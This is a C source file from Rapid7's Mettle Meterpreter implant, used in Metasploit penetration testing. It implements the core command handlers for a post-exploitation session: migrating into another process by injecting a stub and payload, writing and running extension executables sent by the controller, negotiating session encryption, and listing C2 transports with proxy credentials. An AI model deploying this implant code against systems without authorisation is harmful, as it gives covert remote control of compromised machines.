/**
 * Copyright 2015 Rapid7
 * @brief Core API calls
 * @file tlv_coreapi.c
 */
#include "crypttlv.h"
#include "log.h"
#include "tlv.h"
#include "command_ids.h"
#include "extensions.h"
#include "util-common.h"
#include "c2.h"
#include "base_inject.h"

#include <mettle.h>
#include <errno.h>
#include <stdlib.h>
#include <unistd.h>
#include <fcntl.h>
#include <limits.h>


#ifdef METTLE_CAN_MIGRATE
struct migrate_context {
	struct mettle *m;
	int release_fd;
};

static void migrate_break_cb(struct c2 *c2, void *arg)
{
	struct migrate_context *migration = arg;
	if (migrate_release(migration->release_fd) == 0)
		ev_break(mettle_get_loop(migration->m), EVBREAK_ALL);
	else
		log_error("migration child did not accept the transport: %s", strerror(errno));
	free(migration);
}

static struct tlv_packet *core_migrate(struct tlv_handler_ctx *ctx)
{
	uint32_t pid, arch, technique;
	size_t payload_len = 0, stub_len = 0;
	struct mettle *m = ctx->arg;
	struct c2 *c2 = mettle_get_c2(m);
	struct tlv_dispatcher *td = ctx->td;

	if (tlv_packet_get_u32(ctx->req, TLV_TYPE_MIGRATE_PID, &pid) < 0 ||
		pid == 0 || pid > INT_MAX ||
		tlv_packet_get_u32(ctx->req, TLV_TYPE_MIGRATE_ARCH, &arch) < 0 ||
		arch != METTLE_MIGRATE_ARCH ||
		tlv_packet_get_u32(ctx->req, TLV_TYPE_MIGRATE_TECHNIQUE, &technique) < 0 ||
		technique != METTLE_MIGRATE_TECHNIQUE)
		return tlv_packet_response_result(ctx, TLV_RESULT_FAILURE);

	const void *payload = tlv_packet_get_raw(ctx->req,
		TLV_TYPE_MIGRATE_PAYLOAD, &payload_len);
	const void *stub = tlv_packet_get_raw(ctx->req,
		TLV_TYPE_MIGRATE_STUB, &stub_len);
	if (!payload || !payload_len)
		return tlv_packet_response_result(ctx, TLV_RESULT_FAILURE);
	if (!stub || !stub_len)
		return tlv_packet_response_result(ctx, TLV_RESULT_FAILURE);

	struct tlv_packet *response = tlv_packet_response_result(ctx, TLV_RESULT_SUCCESS);
	if (!response)
		return NULL;
	struct migrate_context *migration = calloc(1, sizeof(*migration));
	if (!migration) {
		tlv_packet_free(response);
		return tlv_packet_response_result(ctx, TLV_RESULT_FAILURE);
	}
	migration->m = m;
	migration->release_fd = -1;
	int fd = c2_transport_get_socket_fd(c2_get_current_transport(c2));
	if (!migrate((pid_t)pid, arch, stub, stub_len, payload, payload_len, fd,
		&migration->release_fd)) {
		log_error("migration into process %u failed: %s", pid, strerror(errno));
		free(migration);
		tlv_packet_free(response);
		return tlv_packet_response_result(ctx, TLV_RESULT_FAILURE);
	}

	/* Queue the response before arming the drain callback: TCP may send it
	 * synchronously, while HTTP completes it in a later request callback. */
	if (tlv_dispatcher_enqueue_response(td, response) < 0) {
		close(migration->release_fd);
		free(migration);
		tlv_packet_free(response);
		return tlv_packet_response_result(ctx, TLV_RESULT_FAILURE);
	}
	tlv_handler_ctx_free(ctx);
	c2_when_egress_drained(c2, migrate_break_cb, migration);
	return NULL;
}
#endif

static void add_command_id(uint32_t command_id, void *arg)
{
	struct tlv_packet **p = arg;
	*p = tlv_packet_add_u32(*p, TLV_TYPE_UINT, command_id);
}

static struct tlv_packet *core_enumextcmd(struct tlv_handler_ctx *ctx)
{
	struct mettle *m = ctx->arg;
	uint32_t command_id_start = 0, command_id_end = 0;
	tlv_packet_get_u32(ctx->req, TLV_TYPE_UINT, &command_id_start);
	tlv_packet_get_u32(ctx->req, TLV_TYPE_LENGTH, &command_id_end);
	command_id_end += command_id_start;

	struct tlv_dispatcher *td = mettle_get_tlv_dispatcher(m);
	struct tlv_packet *p = tlv_packet_response_result(ctx, TLV_RESULT_SUCCESS);
	tlv_dispatcher_iter_extension_methods(td, command_id_start, command_id_end, add_command_id, &p);
	return p;
}

static struct tlv_packet *core_shutdown(struct tlv_handler_ctx *ctx)
{
	struct tlv_packet *p = tlv_packet_response_result(ctx, TLV_RESULT_SUCCESS);

	// We're done, allow main() to cleanup...
	struct mettle *m = ctx->arg;
	ev_break(mettle_get_loop(m), EVBREAK_ALL);

	return p;
}

static struct tlv_packet *core_get_session_guid(struct tlv_handler_ctx *ctx)
{
	struct mettle *m = ctx->arg;
	struct tlv_dispatcher *td = mettle_get_tlv_dispatcher(m);
	const char *session_guid = tlv_dispatcher_get_session_guid(td);

	struct tlv_packet *p = tlv_packet_response_result(ctx, TLV_RESULT_SUCCESS);
	return tlv_packet_add_raw(p, TLV_TYPE_SESSION_GUID, session_guid, SESSION_GUID_LEN);
}

static struct tlv_packet *core_set_session_guid(struct tlv_handler_ctx *ctx)
{
	size_t guid_len = 0;
	struct mettle *m = ctx->arg;
	struct tlv_dispatcher *td = mettle_get_tlv_dispatcher(m);
	char *guid = tlv_packet_get_raw(ctx->req, TLV_TYPE_SESSION_GUID, &guid_len);

	if (!guid || guid_len != SESSION_GUID_LEN)
		return tlv_packet_response_result(ctx, TLV_RESULT_FAILURE);

	tlv_dispatcher_set_session_guid(td, guid);
	return tlv_packet_response_result(ctx, TLV_RESULT_SUCCESS);
}

static struct tlv_packet *core_machine_id(struct tlv_handler_ctx *ctx)
{
	struct mettle *m = ctx->arg;

	struct tlv_packet *p = tlv_packet_response_result(ctx, TLV_RESULT_SUCCESS);
	return tlv_packet_add_fmt(p, TLV_TYPE_MACHINE_ID,
		"%s:%s", mettle_get_fqdn(m), mettle_get_machine_id(m));
}

static struct tlv_packet *core_set_uuid(struct tlv_handler_ctx *ctx)
{
	size_t uuid_len = 0;
	struct mettle *m = ctx->arg;
	struct tlv_dispatcher *td = mettle_get_tlv_dispatcher(m);
	char *uuid = tlv_packet_get_raw(ctx->req, TLV_TYPE_UUID, &uuid_len);

	if (uuid && uuid_len) {
		tlv_dispatcher_set_uuid(td, uuid, uuid_len);
	}

	return tlv_packet_response_result(ctx, TLV_RESULT_SUCCESS);
}

static struct tlv_packet *core_negotiate_tlv_encryption(struct tlv_handler_ctx *ctx)
{
#ifndef __MINGW32__
	size_t guid_len = 0;
	size_t pkey_len = 0;
	struct mettle *m = ctx->arg;
	struct tlv_dispatcher *td = mettle_get_tlv_dispatcher(m);
	char *guid = tlv_packet_get_raw(ctx->req, TLV_TYPE_SESSION_GUID, &guid_len);
	unsigned char *pkey = tlv_packet_get_raw(ctx->req, TLV_TYPE_RSA_PUB_KEY, &pkey_len);

	if (pkey_len > 0) {
		struct tlv_encryption_ctx* enc_ctx = create_tlv_encryption_context(ENC_AES256);
		if (enc_ctx->key != NULL)
		{
			unsigned char buf[MBEDTLS_MPI_MAX_SIZE] = { '\0' };
			int enc_len = 0;
			if ((enc_len = rsa_encrypt_pkcs(pkey, pkey_len, enc_ctx, buf)) > 0)
			{
				struct tlv_packet *p = tlv_packet_response_result(ctx, TLV_RESULT_SUCCESS);
				p = tlv_packet_add_u32(p, TLV_TYPE_SYM_KEY_TYPE, ENC_AES256);
				p = tlv_packet_add_raw(p, TLV_TYPE_ENC_SYM_KEY, buf, enc_len);
				tlv_dispatcher_add_encryption(td, enc_ctx);
				return p;
			}
		}
	}
#endif
	return tlv_packet_response_result(ctx, TLV_RESULT_FAILURE);
}

static struct tlv_packet *core_loadlib(struct tlv_handler_ctx *ctx)
{
	uint32_t flags;
	size_t extension_len;
	struct mettle *m = ctx->arg;
	struct tlv_dispatcher *td = mettle_get_tlv_dispatcher(m);
	struct tlv_packet *p = NULL;
	struct extension_process *ep = NULL;
	int fd = -1;
	int tlv_result = TLV_RESULT_FAILURE;
	const char *library_path = tlv_packet_get_str(ctx->req, TLV_TYPE_LIBRARY_PATH);
	const char *target_path = tlv_packet_get_str(ctx->req, TLV_TYPE_TARGET_PATH);
	const unsigned char *extension = tlv_packet_get_raw(ctx->req, TLV_TYPE_DATA, &extension_len);

	tlv_packet_get_u32(ctx->req, TLV_TYPE_FLAGS, &flags);
	if (!extension || extension_len == 0) {
		log_error("No extension received");
		goto done;
	}

	if (!library_path) {
		log_error("No extension name specified");
		goto done;
	}

	/* Check if this is a binary image or executable. */
	const char bin_magic_number[] = BIN_MAGIC_NUMBER;
	if (strncmp((const char *)&extension[extension_len - sizeof(bin_magic_number)], bin_magic_number, sizeof(bin_magic_number)) == 0) {
		log_info("Loading extension '%s' from binary image", library_path);

		// Make a copy of this image, don't use the TLV buffer...
		unsigned char *extension_copy = malloc(extension_len);
		if (extension_copy == NULL) {
			log_error("Failed to allocate memory for '%s' binary image", library_path);
			goto done;
		}
		// TODO: free this mem when the extension no longer is running
		memcpy(extension_copy, extension, extension_len);
		ep = extension_start_binary_image(m, library_path, extension, extension_len, NULL);
		if (!ep)
		{
			log_error("Failed to start extension from binary image '%s'", library_path);
			goto done;
		}
	} else {
		/* This is an executable that needs to be saved to the filesystem. */
		log_info("Loading extension '%s' from executable file", library_path);

		fd = open(target_path, O_CREAT|O_WRONLY, 0755);
		if(fd == -1) {
			log_error("Failed to open '%s': %s", target_path, strerror(errno));
			goto done;
		}

		int ret_val = write(fd, extension, extension_len);
		if (ret_val == -1) {
			log_error("Failed to write '%s': %s", target_path, strerror(errno));
			goto done;
		}
		if (ret_val != extension_len) {
			log_error("Failed to write the entire extension '%s' to disk", target_path);
			goto done;
		}
		close(fd);
		fd = -1;

		ep = extension_start_executable(m, target_path, NULL);
		if (!ep)
		{
			log_error("Failed to start extension from file '%s'", target_path);
			goto done;
		}
	}


	tlv_result = TLV_RESULT_SUCCESS;

done:
	if (fd != -1) {
		close(fd);
	}

	if ((tlv_result == TLV_RESULT_SUCCESS) && (ep)) {
		process_write(ep->p, ctx->req, tlv_packet_len(ctx->req));
	} else {
		// Only transmit failures at this point, allowing the extension to send
		// the result itself and thus raise any errors itself.
		p = tlv_packet_response(ctx);
		p = tlv_packet_add_result(p, tlv_result);
	}

	return p;
}

static struct tlv_packet *add_optional_str(struct tlv_packet *p,
	uint32_t type, const char *value)
{
	return value ? tlv_packet_add_str(p, type, value) : p;
}

static struct tlv_packet *add_verb_config(struct tlv_packet *p,
	uint32_t type, const struct c2_verb_config *vc)
{
	if (!p || !vc)
		return p;
	struct tlv_packet *v = tlv_packet_new(type, 0);
	for (int i = 0; i < vc->uri_count; i++)
		v = add_optional_str(v, TLV_TYPE_C2_URI, vc->uris[i]);
	v = tlv_packet_add_u32(v, TLV_TYPE_C2_ENC_INBOUND, vc->enc_inbound);
	v = tlv_packet_add_u32(v, TLV_TYPE_C2_ENC_OUTBOUND, vc->enc_outbound);
	v = tlv_packet_add_u32(v, TLV_TYPE_C2_ENC_UUID, vc->enc_uuid);
	v = tlv_packet_add_u32(v, TLV_TYPE_C2_PREFIX_SKIP, vc->prefix_skip);
	v = tlv_packet_add_u32(v, TLV_TYPE_C2_SUFFIX_SKIP, vc->suffix_skip);
	if (vc->prefix)
		v = tlv_packet_add_raw(v, TLV_TYPE_C2_PREFIX, vc->prefix, vc->prefix_len);
	if (vc->suffix)
		v = tlv_packet_add_raw(v, TLV_TYPE_C2_SUFFIX, vc->suffix, vc->suffix_len);
	v = add_optional_str(v, TLV_TYPE_C2_UUID_PREFIX, vc->uuid_prefix);
	v = add_optional_str(v, TLV_TYPE_C2_UUID_SUFFIX, vc->uuid_suffix);
	v = add_optional_str(v, TLV_TYPE_C2_UUID_GET, vc->uuid_get);
	v = add_optional_str(v, TLV_TYPE_C2_UUID_HEADER, vc->uuid_header);
	v = add_optional_str(v, TLV_TYPE_C2_UUID_COOKIE, vc->uuid_cookie);
	if (!v) {
		tlv_packet_free(p);
		return NULL;
	}
	return tlv_packet_add_child(p, v);
}

static struct tlv_packet *core_transport_list(struct tlv_handler_ctx *ctx)
{
	struct mettle *m = ctx->arg;
	struct c2 *c2 = mettle_get_c2(m);
	struct c2_transport *first = c2_get_current_transport(c2);
	struct c2_transport *t = first;
	struct tlv_packet *p = tlv_packet_response_result(ctx, TLV_RESULT_SUCCESS);
	/* Session expiry is not enforced by Mettle yet. */
	p = tlv_packet_add_u32(p, TLV_TYPE_SESSION_EXPIRY, 0);
#ifdef METTLE_CAN_MIGRATE
	p = tlv_packet_add_u32(p, TLV_TYPE_MIGRATE_TECHNIQUE, METTLE_MIGRATE_TECHNIQUE);
#endif
	while (t && p) {
		const struct c2_transport_config empty = {0};
		struct c2_transport_config *tc = c2_transport_get_config(t);
		const struct c2_transport_config *config = tc ? tc : &empty;
		struct tlv_packet *group = tlv_packet_new(TLV_TYPE_C2, 0);
		group = tlv_packet_add_str(group, TLV_TYPE_C2_URL, c2_transport_uri(t));
		group = tlv_packet_add_u32(group, TLV_TYPE_C2_COMM_TIMEOUT, config->comm_timeout);
		group = tlv_packet_add_u32(group, TLV_TYPE_C2_RETRY_TOTAL, config->retry_total);
		group = tlv_packet_add_u32(group, TLV_TYPE_C2_RETRY_WAIT, config->retry_wait);
		group = add_optional_str(group, TLV_TYPE_C2_UA, c2_transport_ua(t));
		group = add_optional_str(group, TLV_TYPE_C2_PROXY_URL, config->proxy_url);
		group = add_optional_str(group, TLV_TYPE_C2_PROXY_USER, config->proxy_user);
		group = add_optional_str(group, TLV_TYPE_C2_PROXY_PASS, config->proxy_pass);
		group = add_optional_str(group, TLV_TYPE_C2_HEADERS, config->custom_headers);
		group = add_optional_str(group, TLV_TYPE_C2_UUID, config->c2_uuid);
		if (config->cert_hash)
			group = tlv_packet_add_raw(group, TLV_TYPE_C2_CERT_HASH,
				config->cert_hash, config->cert_hash_len);
		group = add_verb_config(group, TLV_TYPE_C2_GET, config->c2_get);
		group = add_verb_config(group, TLV_TYPE_C2_POST, config->c2_post);
		if (!group) {
			tlv_packet_free(p);
			return NULL;
		}
		p = tlv_packet_add_child(p, group);
		t = c2_get_next_transport(t);
		if (t == first)
			break;
	}
	return p;
}

void tlv_register_coreapi(struct mettle *m)
{
	struct tlv_dispatcher *td = mettle_get_tlv_dispatcher(m);

	tlv_dispatcher_add_handler(td, COMMAND_ID_CORE_ENUMEXTCMD, core_enumextcmd, m);
	tlv_dispatcher_add_handler(td, COMMAND_ID_CORE_MACHINE_ID, core_machine_id, m);
	tlv_dispatcher_add_handler(td, COMMAND_ID_CORE_SET_UUID, core_set_uuid, m);
#ifdef METTLE_CAN_MIGRATE
	tlv_dispatcher_add_handler(td, COMMAND_ID_CORE_MIGRATE, core_migrate, m);
#endif
	tlv_dispatcher_add_handler(td, COMMAND_ID_CORE_GET_SESSION_GUID, core_get_session_guid, m);
	tlv_dispatcher_add_handler(td, COMMAND_ID_CORE_SET_SESSION_GUID, core_set_session_guid, m);
	tlv_dispatcher_add_handler(td, COMMAND_ID_CORE_NEGOTIATE_TLV_ENCRYPTION, core_negotiate_tlv_encryption, m);
	tlv_dispatcher_add_handler(td, COMMAND_ID_CORE_LOADLIB, core_loadlib, m);
	tlv_dispatcher_add_handler(td, COMMAND_ID_CORE_SHUTDOWN, core_shutdown, m);
	tlv_dispatcher_add_handler(td, COMMAND_ID_CORE_TRANSPORT_LIST, core_transport_list, m);
}
